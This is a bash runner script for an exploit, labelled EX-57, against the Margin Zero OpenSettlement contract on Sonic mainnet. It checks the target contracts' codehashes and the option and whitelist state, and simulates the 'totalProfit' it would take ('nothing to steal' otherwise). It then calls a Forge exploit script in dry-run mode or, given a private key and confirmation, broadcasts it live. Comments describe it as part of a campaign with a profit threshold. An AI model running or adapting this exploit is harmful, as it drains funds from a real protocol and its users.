#!/usr/bin/env bash
# EX-57 Margin Zero OpenSettlement exploit — guarded runner (Sonic mainnet, chain 146).
# DEFAULTS TO DRY-RUN. Never put keys/key-bearing RPC URLs in files; use env vars only.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
case "$MODE" in --dry-run|--broadcast) ;; *) echo "usage: $0 [--dry-run|--broadcast]" >&2; exit 2;; esac

: "${RPC_URL:?export RPC_URL (Sonic mainnet JSON-RPC, chain id 146)}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-https://rpc.soniclabs.com}"

OPEN_SETTLEMENT="0x7Da345f6c8746d1E3818410846f480De4f17A722"
MARKET="0x76D6253c915721F62DDaDB2491cD10dB1DACD652"
HANDLER="0x6a5660a471AE692f4342e167F38697528159fbf5"
SWAPPER="0x9AC5B1D73011a75C8D34155F69560A7a2a7D33e0"
POSITION_MANAGER="0xC87520C85c56Eb83122ABA145912A5F7a7f927c5"
GOGLZ="0x9fDbC3f8Abc05Fa8f3Ad3C17D2F806c1230c4564"
WS="0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38"
POOL="0x1f4eFC47e5A5Ab6539d95A76e2dDE6d74462acEa"
HOOK="0xDb0Da9A929aC30E123695EEa8E44B1e167213dCb"
OPTION3_LIQ="20242720515177556895393"

EXPECTED_CODEHASH_OPEN_SETTLEMENT="0x3177cae194a17dec2bfa653ab432d199a38f8d9ffb804cbdda1518f2cafaaa7d"
EXPECTED_CODEHASH_MARKET="0xd4cb108f80f61eec4a9c9f3585c1bc683daafe730af6d772961f551278622246"
EXPECTED_CODEHASH_HANDLER="0x61e0d3949328381583c532462a10cbbb7e2d44c6565e588886bbb4aa76622fc1"
EXPECTED_CODEHASH_SWAPPER="0x39dfd078008838d5d1602cdd4b2762edef7a5168bc3a5de27f894222e192c192"
EXPECTED_CODEHASH_POSITION_MANAGER="0x5e8209ecc4a1ffee78ed3d6429b49394576230d9d80dc0ad47bc2f7c54dd6690"
EXPECTED_CODEHASH_GOGLZ="0x39d77671f212faecba54cfe8334747b3be103b6f9fbedbe5945e15cc1b5bcc0c"
EXPECTED_CODEHASH_WS="0xfbd5d84b325c1e0a582f906715f0bb83fa2fa5a67c3c35d7839cb969bbc7f331"
EXPECTED_CODEHASH_POOL="0x64280a9c8c87b138cbc49fabb2fe3f2ed5f4456119a1d7199138eff00b6f9e10"
EXPECTED_CODEHASH_HOOK="0xaab9ad2dc8b79ef18ad3d712e99cb87bc526e8901431fcce39af2100c4b8ea92"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "146" ]]; then echo "ABORT: RPC_URL chain id=$chain_id expected 146 (Sonic)" >&2; exit 1; fi
head=$(cast block-number --rpc-url "$RPC_URL")
if [[ "$MODE" == "--broadcast" ]]; then B="$head"; else B="${PIN_BLOCK:-$head}"; fi
block_ts=$(cast block "$B" --rpc-url "$RPC_URL" | awk '/^timestamp /{print $2; exit}')
echo "EX-57 preflight"
echo "  chain_id=146 head=$head pin_block=$B block_ts=$block_ts"

check_code() {
  local name="$1" addr="$2" expected="$3"
  local code hash
  code=$(cast code "$addr" --block "$B" --rpc-url "$RPC_URL" | tr -d '\n')
  hash=$(cast keccak "$code")
  if [[ "${hash,,}" != "${expected,,}" ]]; then
    echo "ABORT: $name codehash mismatch: got $hash expected $expected" >&2
    exit 1
  fi
  echo "  codehash $name OK ($hash)"
}
check_code OpenSettlement "$OPEN_SETTLEMENT" "$EXPECTED_CODEHASH_OPEN_SETTLEMENT"
check_code Market "$MARKET" "$EXPECTED_CODEHASH_MARKET"
check_code Handler "$HANDLER" "$EXPECTED_CODEHASH_HANDLER"
check_code Swapper "$SWAPPER" "$EXPECTED_CODEHASH_SWAPPER"
check_code PositionManager "$POSITION_MANAGER" "$EXPECTED_CODEHASH_POSITION_MANAGER"
check_code GOGLZ "$GOGLZ" "$EXPECTED_CODEHASH_GOGLZ"
check_code wS "$WS" "$EXPECTED_CODEHASH_WS"
check_code Pool "$POOL" "$EXPECTED_CODEHASH_POOL"
check_code Hook "$HOOK" "$EXPECTED_CODEHASH_HOOK"

call_uint() { cast call "$1" "$2" "${@:3}" --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}'; }

opt_ids=$(call_uint "$MARKET" "optionIds()(uint256)")
if (( opt_ids < 3 )); then echo "ABORT: optionIds=$opt_ids < 3" >&2; exit 1; fi
owner3=$(cast call "$MARKET" "ownerOf(uint256)(address)" 3 --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
if [[ "${owner3,,}" == "0x0000000000000000000000000000000000000000" ]]; then echo "ABORT: option 3 owner zero" >&2; exit 1; fi
opdata=$(cast call "$MARKET" "opData(uint256)(uint256,uint256,int24,int24,bool)" 3 --block "$B" --rpc-url "$RPC_URL")
expiry=$(echo "$opdata" | awk 'NR==2{print $1}')
if (( expiry >= block_ts )); then echo "ABORT: option 3 not expired expiry=$expiry block_ts=$block_ts" >&2; exit 1; fi
optick=$(cast call "$MARKET" "opTickMap(uint256,uint256)(address,address,address,int24,int24,uint256)" 3 0 --block "$B" --rpc-url "$RPC_URL")
liq=$(echo "$optick" | awk 'NR==6{print $1}')
if (( liq < OPTION3_LIQ )); then echo "ABORT: option 3 liquidityToUse=$liq < $OPTION3_LIQ (already settled?)" >&2; exit 1; fi

fee_proto=$(call_uint "$OPEN_SETTLEMENT" "settleFeeProtocol()(uint256)")
fee_pub=$(call_uint "$OPEN_SETTLEMENT" "settleFeePublic()(uint256)")
if [[ "$fee_proto" != "0" || "$fee_pub" != "0" ]]; then
  echo "ABORT: settlement fees changed (protocol=$fee_proto public=$fee_pub); expected 0/0" >&2; exit 1
fi
settler=$(cast call "$MARKET" "settlers(address)(bool)" "$OPEN_SETTLEMENT" --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
swapper_ok=$(cast call "$MARKET" "approvedSwapper(address)(bool)" "$SWAPPER" --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
hook_ok=$(cast call "$MARKET" "approvedHooks(address)(bool)" "$HOOK" --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
pool_ok=$(cast call "$MARKET" "approvedPools(address)(bool)" "$POOL" --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
ttl_ok=$(cast call "$MARKET" "approvedTTLs(uint256)(bool)" 86400 --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
handler_ok=$(cast call "$POSITION_MANAGER" "whitelistedHandlers(address)(bool)" "$HANDLER" --block "$B" --rpc-url "$RPC_URL" | awk 'NR==1{print $1}')
for pair in "settler:$settler" "swapper:$swapper_ok" "hook:$hook_ok" "pool:$pool_ok" "ttl86400:$ttl_ok" "handler:$handler_ok"; do
  if [[ "${pair#*:}" != "true" ]]; then echo "ABORT: $pair must be true" >&2; exit 1; fi
done
echo "  optionIds=$opt_ids owner3=$owner3 expiry=$expiry liquidityToUse=$liq"
echo "  openSettle whitelist OK; settleFeeProtocol=0 settleFeePublic=0"

# Simulate openSettle(optionId=3, settleParams.optionId=3) to read live totalProfit without mutating state.
sim=$(cast call "$OPEN_SETTLEMENT" \
  "openSettle(address,uint256,(uint256,address[],bytes[],uint256[]))(uint256,uint256,address,address,bool)" \
  "$MARKET" 3 \
  "(3,[$SWAPPER],[0x00000000000000000000000000000000000000000000000000000000000000640000000000000000000000000000000000000000000000000000000000000000],[$OPTION3_LIQ])" \
  --from 0x000000000000000000000000000000000000bEEF --block "$B" --rpc-url "$RPC_URL")
profit=${sim%% *}
if (( profit <= 0 )); then echo "ABORT: simulated totalProfit=$profit (nothing to steal)" >&2; exit 1; fi
profit_goglz=$(python3 -c "print(int('$profit')/1e18)")
echo "  simulated option3 profit_wei=$profit ($profit_goglz GOGLZ)"
echo "  WARNING: NO-GO economics: net after gas+bridge ~\$0.91 (<\$5 campaign threshold); see ../REPORT.md"

EXEC_VALUE_WEI="${EXEC_VALUE_WEI:-2000000000000000}"
if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (keyless local simulation; no tx broadcast)"
  DRY_RUN=1 EXEC_VALUE_WEI="$EXEC_VALUE_WEI" forge script script/EX57Exploit.s.sol:EX57Exploit \
    --rpc-url "$RPC_URL" --fork-block-number "$B" -vv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

# Broadcast gates
: "${PRIVATE_KEY:?set PRIVATE_KEY env for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast (EX-57 is NO-GO economics)" >&2; exit 1
fi
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "146" ]]; then echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 146" >&2; exit 1; fi
sender=$(cast wallet address --private-key "$PRIVATE_KEY")
sender_bal=$(cast balance "$sender" --rpc-url "$BROADCAST_RPC_URL")
min_bal=$(( EXEC_VALUE_WEI + 200000000000000000 ))
if (( sender_bal < min_bal )); then
  echo "ABORT: sender $sender S balance=$sender_bal < required $min_bal (value + 0.2 S gas reserve)" >&2; exit 1
fi
echo "  sender=$sender balance_wei=$sender_bal exec_value_wei=$EXEC_VALUE_WEI"
echo "  broadcast_rpc=$BROADCAST_RPC_URL (no protected Sonic relay verified; direct node submission; atomic executor)"
echo "  CONFIRM_BROADCAST accepted; broadcasting deployment + atomic execute..."
DRY_RUN=0 EXEC_VALUE_WEI="$EXEC_VALUE_WEI" forge script script/EX57Exploit.s.sol:EX57Exploit \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvv
echo "BROADCAST complete. Verify on https://sonicscan.org/address/$MARKET and https://sonicscan.org/address/$OPEN_SETTLEMENT"
